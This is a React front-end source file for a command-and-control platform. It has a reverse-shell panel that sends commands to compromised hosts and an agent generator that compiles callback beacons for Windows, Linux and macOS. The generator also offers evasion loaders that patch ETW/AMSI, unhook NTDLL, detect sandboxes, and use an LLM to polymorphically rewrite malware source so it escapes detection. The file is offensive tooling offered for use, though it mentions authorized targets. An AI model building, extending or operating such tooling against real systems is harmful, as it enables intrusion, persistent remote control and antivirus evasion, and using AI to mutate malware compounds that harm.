"use client";

// c2-shell-panel.tsx — C2 Reverse Shell panel: SSE output streaming + POST command submission (interactive)
// c2-agent-builder.tsx — Agent Generatorpanel: parameters → API → download
import React from "react";

import { CogIcon, DownloadIcon, PackageIcon, ShieldIcon, TerminalIcon, XIcon } from "lucide-react";

import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { ApiError, api, openSSE } from "@/lib/api";
import { apiFetch } from "@/lib/api-fetch";

// ---------- Reverse Shell ----------
export function C2ShellPanel({ beaconId }: { beaconId: string }) {
  const [output, setOutput] = React.useState("");
  const [cmd, setCmd] = React.useState("");
  const [shellId, setShellId] = React.useState("");
  const shellIdRef = React.useRef("");
  const [connected, setConnected] = React.useState(false);
  const esRef = React.useRef<ReturnType<typeof openSSE> | null>(null);
  const outRef = React.useRef<HTMLPreElement>(null);
  const histRef = React.useRef<string[]>([]);
  const hidxRef = React.useRef(-1);

  const append = React.useCallback((s: string) => setOutput((o) => `${o + s}\n`), []);
  React.useEffect(() => {
    if (outRef.current) outRef.current.scrollTop = outRef.current.scrollHeight;
  }, []);

  const connect = React.useCallback(() => {
    if (esRef.current) esRef.current.close();
    const es = openSSE(`/api/tools/c2/shell/ws?session_id=${beaconId}`);
    esRef.current = es;

    es.addEventListener("shell_open", (e) => {
      const d = JSON.parse((e as MessageEvent).data);
      shellIdRef.current = d.shell_id;
      setShellId(d.shell_id);
      setConnected(true);
      setOutput(`[*] Shell established (${d.shell_id})\n`);
    });
    es.addEventListener("output", (e) => {
      const d = JSON.parse((e as MessageEvent).data);
      append(d.text || "");
    });
    es.onerror = () => {
      setConnected(false);
      append("[!] Shell connection lost");
    };
  }, [beaconId, append]);

  const disconnect = React.useCallback(() => {
    if (esRef.current) esRef.current.close();
    esRef.current = null;
    setConnected(false);
    if (shellIdRef.current) {
      void apiFetch(`/tools/c2/shell/${shellIdRef.current}`, {
        method: "DELETE",
      });
    }
  }, []);

  React.useEffect(() => () => disconnect(), [disconnect]);
  React.useEffect(() => {
    disconnect();
    connect();
  }, [disconnect, connect]);

  const send = async () => {
    if (!cmd.trim() || !shellId) return;
    append(`shell> ${cmd}`);
    histRef.current.push(cmd);
    hidxRef.current = -1;
    setCmd("");
    try {
      await apiFetch("/tools/c2/shell/cmd", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ shell_id: shellId, cmd }),
      });
    } catch (e) {
      append(`[!] Send failed: ${e instanceof Error ? e.message : String(e)}`);
    }
  };

  return (
    <div className="flex h-full flex-col text-[11px]">
      <div className="flex items-center gap-1 border-border border-b px-2 py-1">
        <TerminalIcon className="size-3.5 text-destructive" />
        <span className="font-semibold text-foreground">Reverse Shell</span>
        <span
          className={`rounded px-1.5 text-[9px] ${connected ? "bg-green-500/20 text-green-700 dark:text-green-400" : "bg-red-500/20 text-destructive"}`}
        >
          {connected ? "Connected" : "Disconnected"}
        </span>
        {!connected ? (
          <button
            type="button"
            className="ml-auto rounded border border-primary bg-primary/10 px-1.5 py-0.5 text-primary hover:bg-primary/20"
            onClick={connect}
          >
            Connect
          </button>
        ) : (
          <button
            type="button"
            className="ml-auto rounded border border-destructive/30 bg-destructive/10 px-1.5 py-0.5 text-destructive hover:bg-destructive/20"
            onClick={disconnect}
          >
            <XIcon className="size-3" />
          </button>
        )}
      </div>
      <pre
        ref={outRef}
        className="min-h-0 flex-1 overflow-auto whitespace-pre-wrap bg-background px-2 py-1 font-mono text-green-700 dark:text-green-400"
      >
        {output || "(Click “Connect” to establish an interactive shell)"}
      </pre>
      <div className="flex items-center gap-1 border-border border-t px-2 py-1">
        <span className="shrink-0 font-mono text-destructive">shell&gt;</span>
        <input
          className="flex-1 bg-transparent font-mono text-foreground outline-none placeholder:text-muted-foreground"
          placeholder={connected ? "Enter a command (Enter to send, ↑↓ for history)" : "Connect first…"}
          value={cmd}
          disabled={!connected}
          onChange={(e) => setCmd(e.target.value)}
          onKeyDown={(e) => {
            if (e.key === "Enter") void send();
            if (e.key === "ArrowUp") {
              e.preventDefault();
              const h = histRef.current;
              if (!h.length) return;
              hidxRef.current = hidxRef.current < 0 ? h.length - 1 : Math.max(0, hidxRef.current - 1);
              setCmd(h[hidxRef.current]);
            }
            if (e.key === "ArrowDown") {
              e.preventDefault();
              const h = histRef.current;
              if (hidxRef.current >= 0 && hidxRef.current < h.length - 1) {
                hidxRef.current++;
                setCmd(h[hidxRef.current]);
              } else {
                hidxRef.current = -1;
                setCmd("");
              }
            }
          }}
        />
      </div>
    </div>
  );
}

// ---------- Agent Generator ----------
// One-click payload in the CS/vshell style: select a listener + platform format → actual beacon binary (connection settings
// embedded at compile time); download and deploy. The old version only assembled configuration JSON locally and required users to compile with their own toolchain.
type ListenerLite = { id: string; name: string; host: string; port: number; protocol: string };

const AGENT_FORMATS: { value: string; label: string }[] = [
  { value: "amd64_exe", label: "Windows x64 EXE" },
  { value: "x86_exe", label: "Windows x86 EXE" },
  { value: "amd64_dll", label: "Windows x64 DLL" },
  { value: "amd64_exe_g", label: "Windows x64 EXE (debug build)" },
  { value: "linux_elf", label: "Linux x64 ELF" },
  { value: "linux_elf_g", label: "Linux x64 ELF (debug build)" },
  { value: "linux_arm64", label: "Linux ARM64 ELF" },
  { value: "darwin_amd64", label: "macOS Intel (x64)" },
  { value: "darwin_arm64", label: "macOS Apple Silicon (ARM64)" },
  { value: "shellcode", label: "Shellcode (donut)" },
];

export function C2AgentBuilder() {
  const [listeners, setListeners] = React.useState<ListenerLite[]>([]);
  const [listenerId, setListenerId] = React.useState("");
  const [format, setFormat] = React.useState("amd64_exe");
  const [technique, setTechnique] = React.useState("t1_classic");
  const [aiPoly, setAiPoly] = React.useState(false);
  const [interval_, setInterval_] = React.useState(5);
  const [jitter, setJitter] = React.useState(20);
  // Callback address override: manually specify for cloud/reverse proxy/cross-network deployments (blank = current access address + listener port)
  const [srvOverride, setSrvOverride] = React.useState(() => localStorage.getItem("forang_c2_server") || "");
  const [result, setResult] = React.useState<{
    url: string;
    filename: string;
    size: number;
    sha256: string;
    server: string;
    downloadUrl?: string;
  } | null>(null);
  const [busy, setBusy] = React.useState(false);
  const [err, setErr] = React.useState("");

  const loadListeners = React.useCallback(async () => {
    try {
      const r = await api.c2Listeners();
      const list = ((r as unknown as { data: ListenerLite[] }).data ?? []).map((l: ListenerLite) => ({
        id: l.id,
        name: l.name,
        host: l.host,
        port: l.port,
        protocol: l.protocol,
      }));
      setListeners(list);
      setErr("");
      if (list.length > 0 && !listenerId) setListenerId(list[0].id);
    } catch (e) {
      // 503 means the teamserver connection is unconfigured, not down. Say which, and point
      // at the fix: the operator otherwise reads "unreachable" and hunts a server that was
      // never wired up.
      const status = e instanceof ApiError ? e.status : 0;
      const detail = e instanceof Error ? e.message : String(e);
      setErr(
        status === 503
          ? `No C2 teamserver configured. Set the goc2 URL and admin token in the C2 console's Settings, then reopen this panel. (${detail})`
          : `Failed to load listeners: ${detail}`,
      );
    }
  }, [listenerId]);

  React.useEffect(() => {
    void loadListeners();
  }, [loadListeners]);

  const build = async () => {
    if (!listenerId) {
      setErr("Please select a listener first");
      return;
    }
    setBusy(true);
    setErr("");
    setResult(null);
    try {
      const srv = srvOverride.trim();
      localStorage.setItem("forang_c2_server", srv);
      const { blob, filename, server, downloadUrl } = await api.c2Generate({
        listener_id: listenerId,
        format,
        ...(srv ? { server: srv } : {}),
      });
      const buf = await blob.arrayBuffer();
      // WebCrypto is available only in secure contexts (HTTPS/localhost); on HTTP deployments, skip hashing as a fallback
      let sha256 = "";
      if (typeof crypto !== "undefined" && crypto.subtle) {
        const digest = await crypto.subtle.digest("SHA-256", buf);
        sha256 = Array.from(new Uint8Array(digest))
          .map((b) => b.toString(16).padStart(2, "0"))
          .join("");
      }
      const url = URL.createObjectURL(blob);
      setResult({ url, filename, size: blob.size, sha256, server, downloadUrl });
    } catch (e) {
      setErr(e instanceof Error ? e.message : String(e));
    } finally {
      setBusy(false);
    }
  };

  const loaderBuild = async () => {
    if (!listenerId) {
      setErr("Please select a listener first");
      return;
    }
    setBusy(true);
    setErr("");
    setResult(null);
    try {
      const srv = srvOverride.trim();
      localStorage.setItem("forang_c2_server", srv);
      const { blob, filename, downloadUrl } = await api.c2LoaderGenerate({
        listener_id: listenerId,
        technique,
        ai_poly: aiPoly && technique !== "t0_drop",
        ...(srv ? { server: srv } : {}),
      });
      const url = URL.createObjectURL(blob);
      setResult({ url, filename, size: blob.size, sha256: "", server: "", downloadUrl });
    } catch (e) {
      setErr(e instanceof Error ? e.message : String(e));
    } finally {
      setBusy(false);
    }
  };

  // Programmatic download(<a download> may not work for blob URLs in some browsers/policies, causing the filename to become a UUID)
  const forceDownload = (url: string, filename: string, directUrl?: string) => {
    // Prefer direct links: the server Content-Disposition provides the native filename (fallback when managed browsers ignore blob attributes)
    if (directUrl) {
      // Hidden iframe download: avoid navigating the current page (window.location.href would leave the platform)
      const iframe = document.createElement("iframe");
      iframe.style.display = "none";
      iframe.src = directUrl;
      document.body.appendChild(iframe);
      setTimeout(() => {
        document.body.removeChild(iframe);
      }, 30000);
      return;
    }
    // Managed browsers (“Managed by your organization”) may ignore the download attribute on blob URLs —
    // octet-stream MIME + title + download together ensure the filename
    const a = document.createElement("a");
    a.href = url;
    a.download = filename;
    a.title = filename;
    a.type = "application/octet-stream";
    a.style.display = "none";
    document.body.appendChild(a);
    a.click();
    setTimeout(() => {
      document.body.removeChild(a);
    }, 100);
  };

  const sel = listeners.find((l) => l.id === listenerId);

  return (
    <div className="mx-auto max-w-2xl space-y-3 text-sm">
      <div className="flex items-center gap-2">
        <PackageIcon className="size-5 text-primary" />
        <span className="font-semibold text-base">Agent Generator</span>
        <span className="rounded bg-muted px-1.5 py-0.5 text-[10px] text-muted-foreground">
          Connection settings embedded at compile time · download and deploy
        </span>
      </div>

      {err && <div className="rounded border border-red-500/40 bg-red-500/10 p-2 text-destructive text-xs">{err}</div>}

      <div className="grid grid-cols-1 gap-3 sm:grid-cols-2">
        <div className="sm:col-span-2">
          <label htmlFor="c2-agent-listener" className="mb-1 block text-muted-foreground text-xs">
            Listener (callback target)
          </label>
          <select
            id="c2-agent-listener"
            className="w-full rounded border bg-card p-2 text-foreground text-sm"
            value={listenerId}
            onChange={(e) => setListenerId(e.target.value)}
          >
            {listeners.length === 0 && <option value="">(No listeners available)</option>}
            {listeners.map((l) => (
              <option key={l.id} value={l.id}>
                {l.name} · {l.host}:{l.port} ({l.protocol})
              </option>
            ))}
          </select>
        </div>
        <div className="sm:col-span-2">
          <label htmlFor="c2-agent-format" className="mb-1 block text-muted-foreground text-xs">
            Payload format
          </label>
          <select
            id="c2-agent-format"
            className="w-full rounded border bg-card p-2 text-foreground text-sm"
            value={format}
            onChange={(e) => setFormat(e.target.value)}
          >
            {AGENT_FORMATS.map((f) => (
              <option key={f.value} value={f.value}>
                {f.label}
              </option>
            ))}
          </select>
        </div>
        <div>
          <label htmlFor="c2-agent-srv" className="mb-1 block text-muted-foreground text-xs">
            Callback address override (optional, host:port — set for cloud/reverse proxy/cross-network deployments;
            blank = use current access address + listener port)
          </label>
          <Input
            id="c2-agent-srv"
            type="text"
            className="w-full rounded border bg-transparent p-2 font-mono text-sm"
            value={srvOverride}
            onChange={(e) => setSrvOverride(e.target.value)}
            placeholder="e.g. 1.2.3.4:18248 (allow this port in the cloud security group)"
          />
        </div>
        <div>
          <label htmlFor="c2-agent-interval" className="mb-1 block text-muted-foreground text-xs">
            Callback interval (seconds; adjustable with the sleep command after deployment)
          </label>
          <Input
            id="c2-agent-interval"
            type="number"
            className="w-full rounded border bg-transparent p-2 text-sm"
            value={interval_}
            onChange={(e) => setInterval_(Number(e.target.value) || 5)}
          />
        </div>
        <div>
          <label htmlFor="c2-agent-jitter" className="mb-1 block text-muted-foreground text-xs">
            Jitter (%)
          </label>
          <Input
            id="c2-agent-jitter"
            type="number"
            className="w-full rounded border bg-transparent p-2 text-sm"
            value={jitter}
            onChange={(e) => setJitter(Number(e.target.value) || 20)}
          />
        </div>
      </div>

      <Button type="button" className="w-fit" onClick={build} disabled={busy || listeners.length === 0}>
        <CogIcon className="size-4" /> {busy ? "Generating…" : "Generate Agent Payload"}
      </Button>

      <div className="space-y-2 rounded border border-amber-500/40 bg-amber-500/5 p-3">
        <div className="flex items-center gap-2 font-semibold text-amber-700 text-xs dark:text-amber-400">
          <ShieldIcon className="size-4" /> Evasion loader (shellcode → randomized-key template → recompile)
        </div>
        <select
          className="w-full rounded border bg-card p-2 text-foreground text-sm"
          value={technique}
          onChange={(e) => setTechnique(e.target.value)}
        >
          <option value="t0_drop">
            T0 Stable: embedded encrypted beacon → execute from disk with a random filename (most reliable callback)
          </option>
          <option value="t1_classic">
            T1 Classic: HellsGate + DoubleXOR + IPv4 + ETW/AMSI patches + NTDLL unhooking
          </option>
          <option value="t3_sleep">
            T3 High Evasion: + VEH protection + sleep obfuscation + deep sandbox detection + behavior delays
          </option>
        </select>
        <label className="flex items-center gap-2 text-muted-foreground text-xs">
          <input
            type="checkbox"
            checked={aiPoly && technique !== "t0_drop"}
            disabled={technique === "t0_drop"}
            onChange={(e) => setAiPoly(e.target.checked)}
          />
          {technique === "t0_drop"
            ? "AI polymorphic transformation is supported only for shellcode builds (T1/T3) — T0 embeds the full EXE; the key is still randomized each time"
            : "AI source-level polymorphic transformation (LLM meaning-preserving rewrite + build verification; new source structure each time; +30–90 seconds)"}
        </label>
        <Button type="button" className="w-fit" onClick={loaderBuild} disabled={busy || listeners.length === 0}>
          <CogIcon className="size-4" /> {busy ? "Generating…" : "Generate Evasion Loader"}
        </Button>
      </div>

      {result && (
        <div className="space-y-1 rounded border border-green-500/40 bg-green-500/10 p-3">
          <div className="flex items-center justify-between">
            <span className="font-medium text-green-600 text-sm">
              ✓ {result.filename} generated ({result.size} bytes)
            </span>
            <Button
              type="button"
              onClick={() => forceDownload(result.url, result.filename, result.downloadUrl)}
              variant="outline"
              size="sm"
            >
              <DownloadIcon className="size-3" /> Download
            </Button>
          </div>
          {result.sha256 && (
            <div className="break-all font-mono text-[10px] text-muted-foreground">sha256: {result.sha256}</div>
          )}
          {result.server && (
            <div className="text-[10px] text-muted-foreground">
              Embedded callback address: {result.server} · Run on an authorized target to connect back to{" "}
              {sel ? `Listener ${sel.name}` : "the selected listener"} ; adjust callback interval/jitter after
              deployment using the sleep task
            </div>
          )}
        </div>
      )}
    </div>
  );
}
